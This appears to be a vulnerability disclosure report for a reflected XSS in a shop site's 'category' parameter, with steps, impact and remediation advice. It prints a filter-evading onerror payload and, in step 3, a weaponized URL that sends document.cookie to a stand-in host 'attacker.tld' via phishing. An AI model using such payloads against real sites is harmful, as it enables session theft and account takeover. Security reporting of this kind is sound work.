## Title
Unauthenticated Reflected XSS in Shop `category` Parameter Allows Arbitrary JavaScript Execution

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
An unauthenticated Reflected Cross-Site Scripting (`XSS`) vulnerability exists in the shop page at `https://shop.pwnedbox.site/`. The `category` and `sort` parameters appear in the URL and reflect user input into the HTTP response without context-aware output encoding. A mixed-case `<imG>` tag with an `onerror` handler and Unicode-escaped `alert()` executes arbitrary JavaScript in a victim's browser.


## Vulnerable Endpoint
`https://shop.pwnedbox.site/`

## Payload Used
```
  cybrnoob'"<><imG src=x onerror=\u0061lert(1)>
```
## POC / Steps to Reproduce
1. Interacting with the UI at `https://shop.pwnedbox.site/` reveals that the filter parameters `category` and `sort` appear in the URL bar.
    <img width="960" height="540" alt="SCR-20261129-tohh" src="https://github.com/user-attachments/assets/aecca5f2-15b0-4ad3-88dc-00eb71996ebc" />

2. Inject the payload `cybrnoob'"<><imG src=x onerror=\u0061lert(1)>` and observe that the payload is executed and reflected in the source code.
   <img width="960" height="540" alt="SCR-20261129-tpkz" src="https://github.com/user-attachments/assets/68186b40-f0a0-43e7-8d26-9b36d0cebfb4" />
 
3. Craft a weaponized URL (e.g., `https://shop.pwnedbox.site/?category=<imG src=x onerror=\u0066etch('https://attacker.tld/steal?c='+document.cookie)>`) and deliver it to a victim via phishing, malicious link, or social engineering; upon opening the link, the payload executes in the victim's browser origin without any user interaction beyond clicking the link.

## Impact / Risk
1. An attacker can steal session cookies and impersonate the victim.
2. Malicious script can display fake login forms and steal credentials.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
